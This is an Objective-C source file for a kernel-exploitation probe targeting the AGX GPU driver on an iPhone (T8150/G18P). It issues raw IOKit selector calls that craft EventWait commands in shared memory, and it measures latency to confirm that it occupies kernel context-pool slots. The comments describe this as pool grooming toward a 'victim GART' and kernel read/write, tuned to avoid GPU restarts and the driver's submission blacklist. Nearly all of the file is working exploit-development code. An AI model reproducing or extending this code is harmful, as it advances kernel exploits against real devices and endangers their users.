// pool_clean — verify the CLEAN pool-ctx occupancy recipe on iPhone Air (T8150).
//
// Background (why this probe exists):
//   Session 17 pinned a core contradiction: on all known paths "occupying a
//   context slot" and "staying clean" were mutually exclusive.
//     - type 1 SignalEvent executes cleanly but AGXBlockFence::prepare never
//       calls pool_alloc, so it does NOT occupy a slot.
//     - Metal AGXCL replay occupies a slot but faults every time (v16 oracle).
//     - The only block-independent allocator (AGXPerfCtrSampler vt+0xb0,
//       0x856fb94) is reachable only via selectors gated by the private
//       entitlement com.apple.private.agx.performance-spi.
//
//   Public work (rowanwang67/sptm-uat-tlbi-race-analysis, 2026-12-29) resolved
//   this on A15 via a DIFFERENT command: the event-WAIT command 65540 (0x10004).
//   Its handler sub_17F224 begins with:
//       if (current_event_value >= threshold) { unlock_event(); return 1; }
//   so:
//     - pre-satisfied threshold  -> early return, NO descriptor, NO pool_alloc
//                                   (a FALSE pressure source, 4-41us)
//     - threshold == -1          -> real pool_alloc, but the GPU wait never
//                                   satisfies -> timeout -> Channel error ->
//                                   GPURestart + "Deny submissions" blacklist
//     - CLEAN RECIPE: threshold T strictly ABOVE the current event value, then
//       immediately signal T after submit. Real pool_alloc, microsecond wait.
//       Reported 23,320 submits with 0 Channel error / 0 GPURestart / 0 Deny,
//       and bimodal latency (fast 8-17us vs slow 50-180us) matching
//       Gart+488 != -1 fast path vs re-bind through SPTM EP10.
//
//   THIS PROBE PORTS THAT RECIPE TO T8150 / G18P AND VERIFIES IT INDEPENDENTLY.
//   We do NOT take the public claim on faith. Three things must be proven here:
//     (1) the command is accepted on G18P (kr=0, o0=0),
//     (2) it is CLEAN (recoveryCount delta == 0),
//     (3) it ACTUALLY OCCUPIES A SLOT — proven by the bimodal latency signature
//         plus a deliberate contrast against the pre-satisfied no-op, which
//         must be measurably FASTER. Without (3) we would repeat the exact
//         mistake the public writeup corrected.
//
// Phases:
//   P0 control : pre-satisfied threshold (expect fast no-op, proves early-exit)
//   P1 clean   : stepping threshold + immediate signal, N rounds on 1 conn
//   P2 scale   : many connections each doing stepping rounds (pool pressure)
//   P3 contrast: threshold = -1 on ONE conn, ONE submit, then immediately
//                signal a huge value to rescue it before the GPU times out.
//                This is the "does it really occupy" positive control.
//                Guarded: single submit only, never burst (burst = blacklist).
//
// Hard constraints: pure userspace, no KRW, no private entitlement, never
// resubmit a victim GART, background queue + _exit(0), device stays 24A437.

#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <stdarg.h>
#include <time.h>
#include <mach/mach.h>

static FILE* lf = NULL;
static void logline(const char* fmt, ...) {
    char buf[2048]; va_list ap; va_start(ap, fmt); vsnprintf(buf, sizeof(buf), fmt, ap); va_end(ap);
    fprintf(stderr, "%s", buf);
    if (lf) { fprintf(lf, "%s", buf); fflush(lf); }
}

static double nowUs(void) {
    struct timespec ts; clock_gettime(CLOCK_MONOTONIC, &ts);
    return ts.tv_sec * 1e6 + ts.tv_nsec / 1e3;
}

// Userspace GPU-restart oracle (Session 16). Works over network pairing.
static uint64_t readRecoveryCount(void) {
    io_service_t acc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));
    if (!acc) return UINT64_MAX;
    uint64_t val = UINT64_MAX;
    CFTypeRef v = IORegistryEntryCreateCFProperty(acc, CFSTR("PerformanceStatistics"), kCFAllocatorDefault, 0);
    if (v) {
        NSDictionary* d = (__bridge_transfer NSDictionary*)v;
        NSNumber* n = d[@"recoveryCount"];
        if (n) val = n.unsignedLongLongValue;
    }
    IOObjectRelease(acc);
    return val;
}

struct RawConn {
    io_connect_t c;
    uint64_t qid;
    uint32_t ridA, ridB;      // shmem SIDs: A = kernelCommand (S1), B = segmentList (S2)
    uint64_t vaA, vaB;        // CPU-writable aliases
    uint32_t eid;             // event port read from MTLSharedEvent+8 (proven path)
    uint64_t k;               // strictly increasing step counter
};

// sel 6 (queue) -> sel 14 (notif queue) -> sel 24 (bind) -> sel 12 x2 (shmem).
// Sequence already proven on this device by signal_steal.
static int openRaw(io_service_t svc, RawConn* rc) {
    memset(rc, 0, sizeof(*rc));
    if (IOServiceOpen(svc, mach_task_self(), 1, &rc->c) != KERN_SUCCESS) return -1;
    uint8_t qIn[0x410] = {0}, qOut[16] = {0}; size_t qOutSz = 16;
    IOConnectCallMethod(rc->c, 6, NULL, 0, qIn, 0x410, NULL, NULL, qOut, &qOutSz);
    rc->qid = *(uint64_t*)qOut;
    uint64_t nsIn[2] = {0x100, 0x28}; uint8_t nOut[16] = {0}; size_t nOutSz = 16;
    IOConnectCallMethod(rc->c, 14, nsIn, 2, NULL, 0, NULL, NULL, nOut, &nOutSz);
    uint64_t nqId = *(uint32_t*)(nOut + 8);
    uint64_t bIn[2] = {rc->qid, nqId};
    IOConnectCallMethod(rc->c, 24, bIn, 2, NULL, 0, NULL, NULL, NULL, NULL);
    uint64_t in2[2] = {1, 0x10000}; uint8_t oA[16] = {0}, oB[16] = {0}; size_t sA = 16, sB = 16;
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oA, &sA);
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oB, &sB);
    rc->vaA = *(uint64_t*)oA; rc->ridA = *(uint32_t*)(oA + 12);
    rc->vaB = *(uint64_t*)oB; rc->ridB = *(uint32_t*)(oB + 12);
    if (rc->ridA == rc->ridB) return -2;   // must be two DISTINCT shmems
    rc->k = 0;
    return 0;
}

// Event handle: read the port straight out of MTLSharedEvent+8. This is the
// path already PROVEN on this device by signal_steal (Session 16), so we do not
// need sel 28 (whose ABI is undocumented and failed on G18P).
// Signalling is done from the CPU via MTLSharedEvent.signaledValue, which is
// exactly the "immediately signal T after submit" step of the recipe.
static id<MTLSharedEvent> g_evs[64];
static int g_evIdx = 0;

static int createEvent(RawConn* rc, id<MTLDevice> dev) {
    if (g_evIdx >= 64) return -1;
    id<MTLSharedEvent> ev = [dev newSharedEvent];
    if (!ev) return -1;
    g_evs[g_evIdx] = ev;
    uint32_t port = *(uint32_t*)((char*)(__bridge void*)ev + 8);
    if (!port) return -1;
    rc->eid = port;
    // stash the index so signalEvent can find the object
    rc->k = 0;
    g_evIdx++;
    return 0;
}

// Signal via the Metal object (CPU-side), matching the recipe's "sel 30 {eid,T}"
// step. We keep the MTLSharedEvent pointer in a parallel array indexed by the
// order of creation; RawConn stores its port, so look it up by port.
static kern_return_t signalEvent(RawConn* rc, uint64_t value) {
    for (int i = 0; i < g_evIdx; i++) {
        id<MTLSharedEvent> ev = g_evs[i];
        if (!ev) continue;
        uint32_t p = *(uint32_t*)((char*)(__bridge void*)ev + 8);
        if (p == rc->eid) { ev.signaledValue = value; return KERN_SUCCESS; }
    }
    return KERN_FAILURE;
}

// Build the 24-byte EventWait (65540) kernel command in S1, and a kind-1
// segment directory in S2 pointing at it.
//   S1: {u32 cmd=2 (G18P EventWait), u32 size=0x18, u32 eid, u32 pad, u64 threshold}
//   S2: {+8 n=1, +0xc ctrl=0xC0000001, +0x10 start=0, +0x14 end=0x18}
// Layout mirrors the PROVEN SignalEvent recipe (same 24B header shape), with
// op 3 -> 2 (wait) and value -> threshold.
static void buildWait(RawConn* rc, uint64_t threshold) {
    uint8_t* a = (uint8_t*)rc->vaA;
    memset(a, 0, 0x1000);
    *(uint32_t*)(a + 0)  = 2;          // G18P EventWait (cmd_scan: only ids 2/3/4 accepted;
                                       // id=2 blocked ~10.76s until signalled => wait semantics.
                                       // A15 uses 65540 here; T8150 renumbered it to 2.)
    *(uint32_t*)(a + 4)  = 0x18;       // command_size = 24
    *(uint32_t*)(a + 8)  = rc->eid;
    *(uint32_t*)(a + 12) = 0;
    *(uint64_t*)(a + 16) = threshold;  // <-- the field the recipe steps
    uint8_t* b = (uint8_t*)rc->vaB;
    memset(b, 0, 0x1000);
    *(uint32_t*)(b + 8)    = 1;
    *(uint32_t*)(b + 12)   = 0xc0000001;
    *(uint32_t*)(b + 0x10) = 0;
    *(uint32_t*)(b + 0x14) = 0x18;
}

struct SubmitRes { kern_return_t kr; uint64_t o0; double us; };

static SubmitRes submitWait(RawConn* rc, uint64_t threshold) {
    buildWait(rc, threshold);
    uint8_t rec[0x40] = {0};
    *(uint32_t*)rec = rc->ridA; *(uint32_t*)(rec + 4) = rc->ridB;
    uint64_t si[4] = {rc->qid, 0, 1, 0x40};
    uint64_t so[1] = {0}; uint32_t soc = 1;
    double t0 = nowUs();
    kern_return_t kr = IOConnectCallMethod(rc->c, 25, si, 4, rec, 0x40, so, &soc, NULL, NULL);
    double t1 = nowUs();
    SubmitRes r = { kr, so[0], t1 - t0 };
    return r;
}

// One clean round: step threshold above current event value, submit, signal.
//
// IMPORTANT (T8150 difference): cmd_scan showed sel 25 with the wait command
// BLOCKS the calling thread (~10.76s when nothing signals it). So a sequential
// "submit then signal" would deadlock until the GPU timeout. We therefore arm a
// concurrent signaller BEFORE submitting: it spins briefly then signals T, so
// the wait is satisfied in microseconds while the submit call is still inside
// the kernel. This preserves the recipe's intent (threshold strictly above the
// current value at submit time, real pool_alloc path) without self-deadlock.
static SubmitRes cleanRound(RawConn* rc) {
    rc->k += 1;
    uint64_t T = rc->k * 0x1000;
    // capture what the signaller needs
    __block RawConn* prc = rc;
    __block uint64_t Tv = T;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INTERACTIVE, 0), ^{
        // tiny delay so the submit has entered the kernel and created the descriptor
        for (volatile int i = 0; i < 200; i++) {}
        signalEvent(prc, Tv);
    });
    SubmitRes r = submitWait(rc, T);
    // ensure the value is set even if the async block has not run yet
    signalEvent(rc, T);
    return r;
}

static void stats(const char* tag, double* v, int n) {
    if (n <= 0) { logline("[%s] no samples\n", tag); return; }
    double mn = v[0], mx = v[0], sum = 0;
    for (int i = 0; i < n; i++) { if (v[i] < mn) mn = v[i]; if (v[i] > mx) mx = v[i]; sum += v[i]; }
    // bimodality: count fast (<30us) vs slow (>60us)
    int fast = 0, slow = 0, mid = 0;
    for (int i = 0; i < n; i++) {
        if (v[i] < 30) fast++;
        else if (v[i] > 60) slow++;
        else mid++;
    }
    logline("[%s] n=%d min=%.1fus max=%.1fus avg=%.1fus | fast(<30us)=%d mid=%d slow(>60us)=%d\n",
            tag, n, mn, mx, sum / n, fast, mid, slow);
}

static void run(void) {
    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    lf = fopen([[docs stringByAppendingPathComponent:@"pool_clean.log"] UTF8String], "w");
    logline("POOL_CLEAN begin (T8150/G18P: EventWait id=2, stepping-threshold recipe)\n");

    id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
    if (!dev) { logline("no Metal device\n"); fclose(lf); _exit(1); }
    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));
    if (!svc) { logline("no AGXAcceleratorG18P service\n"); fclose(lf); _exit(1); }

    uint64_t rec0 = readRecoveryCount();
    logline("recoveryCount baseline = %llu\n", (unsigned long long)rec0);

    // ---------- P0: connection + event setup ----------
    RawConn c0;
    if (openRaw(svc, &c0) != 0) { logline("P0 openRaw FAILED\n"); fclose(lf); _exit(1); }
    logline("P0 conn ok qid=%llu ridA=%u ridB=%u\n", (unsigned long long)c0.qid, c0.ridA, c0.ridB);
    if (createEvent(&c0, dev) != 0) {
        logline("P0 createEvent FAILED — needs MTLSharedEvent port. Aborting.\n");
        fclose(lf); _exit(1);
    }
    logline("P0 eventPort=%u (from MTLSharedEvent+8, proven path)\n", c0.eid);
    kern_return_t ks = signalEvent(&c0, 0);
    logline("P0 sel30 {eid,0} kr=%#x\n", ks);

    // ---------- P0b: pre-satisfied no-op control ----------
    // threshold == current value (0) -> handler must early-exit, NO pool_alloc.
    double pre[8];
    for (int i = 0; i < 8; i++) {
        SubmitRes r = submitWait(&c0, 0);   // current value is 0 -> pre-satisfied
        pre[i] = r.us;
        if (i == 0) logline("P0b presatisfied first: kr=%#x o0=%llu %.1fus\n", r.kr, (unsigned long long)r.o0, r.us);
    }
    stats("P0b PRESATISFIED (expect no-op, fast)", pre, 8);

    // ---------- P1: clean stepping rounds on one connection ----------
    const int N1 = 60;   // first pass: small, verify mechanism before scaling
    static double lat1[N1];
    int ok1 = 0, err1 = 0; uint64_t o0bad = 0;
    uint64_t recA = readRecoveryCount();
    for (int i = 0; i < N1; i++) {
        SubmitRes r = cleanRound(&c0);
        lat1[i] = r.us;
        if (r.kr == KERN_SUCCESS && r.o0 == 0) ok1++;
        else { err1++; if (r.o0 != 0) o0bad = r.o0;
               if (err1 <= 3) logline("P1 err i=%d kr=%#x o0=%llu %.1fus\n", i, r.kr, (unsigned long long)r.o0, r.us); }
        if ((i % 100) == 0) usleep(2000);   // gentle pacing, never a tight burst
    }
    uint64_t recB = readRecoveryCount();
    logline("P1 CLEAN stepping: ok=%d/%d err=%d lastBadO0=%llu recoveryDelta=%lld\n",
            ok1, N1, err1, (unsigned long long)o0bad, (long long)(recB - recA));
    stats("P1 CLEAN STEPPING", lat1, N1);

    // ---------- P2: scale across many connections (real pool pressure) ----------
    const int NC = 8, NR = 12;   // first pass: modest scale
    static RawConn conns[NC];
    static double lat2[NC * NR];
    int opened = 0, ok2 = 0, err2 = 0, li = 0;
    uint64_t recC = readRecoveryCount();
    for (int j = 0; j < NC; j++) {
        if (openRaw(svc, &conns[j]) != 0) continue;
        if (createEvent(&conns[j], dev) != 0) continue;
        signalEvent(&conns[j], 0);
        opened++;
    }
    logline("P2 opened %d/%d connections with events\n", opened, NC);
    for (int r = 0; r < NR; r++) {
        for (int j = 0; j < opened; j++) {
            SubmitRes s = cleanRound(&conns[j]);
            lat2[li++] = s.us;
            if (s.kr == KERN_SUCCESS && s.o0 == 0) ok2++; else err2++;
        }
        usleep(3000);
    }
    uint64_t recD = readRecoveryCount();
    logline("P2 SCALE: ok=%d err=%d (of %d) recoveryDelta=%lld\n",
            ok2, err2, li, (long long)(recD - recC));
    stats("P2 SCALE (cross-connection pool pressure)", lat2, li);

    // ---------- P3: positive control — does it REALLY occupy? ----------
    // threshold = -1 builds a real descriptor + pool_alloc but can never satisfy.
    // ONE submit only, then rescue immediately by signalling a huge value.
    // Never burst this: the public writeup reports GPURestart + Deny blacklist
    // within 55 tight-loop submits.
    RawConn c3;
    if (openRaw(svc, &c3) == 0 && createEvent(&c3, dev) == 0) {
        signalEvent(&c3, 0);
        uint64_t recE = readRecoveryCount();
        // Pre-arm a rescuer: with threshold -1 the wait can never satisfy, and on
        // T8150 sel 25 blocks the caller. Without a concurrent rescuer this would
        // hang until the GPU timeout and risk a Channel error. Single submit only.
        __block RawConn* p3 = &c3;
        dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INTERACTIVE, 0), ^{
            usleep(20000);   // 20ms: let the descriptor + pool_alloc happen first
            signalEvent(p3, 0x7fffffffffffffffULL);
        });
        SubmitRes r = submitWait(&c3, 0xffffffffffffffffULL);
        logline("P3 UNSAT(-1) single submit: kr=%#x o0=%llu %.1fus\n", r.kr, (unsigned long long)r.o0, r.us);
        signalEvent(&c3, 0x7fffffffffffffffULL);
        usleep(300000);
        uint64_t recF = readRecoveryCount();
        logline("P3 after rescue: recoveryDelta=%lld (0 = rescued cleanly)\n", (long long)(recF - recE));
        // now a normal clean round on the same conn must still work
        SubmitRes r2 = cleanRound(&c3);
        logline("P3 post-rescue clean round: kr=%#x o0=%llu %.1fus\n", r2.kr, (unsigned long long)r2.o0, r2.us);
    } else {
        logline("P3 skipped (conn/event setup failed)\n");
    }

    uint64_t recZ = readRecoveryCount();
    logline("FINAL recoveryCount=%llu totalDelta=%lld\n",
            (unsigned long long)recZ, (long long)(recZ - rec0));
    logline("POOL_CLEAN done\n");
    fclose(lf);
    _exit(0);
}

int main(int argc, char** argv) {
    @autoreleasepool {
        dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{ run(); });
        dispatch_main();
    }
    return 0;
}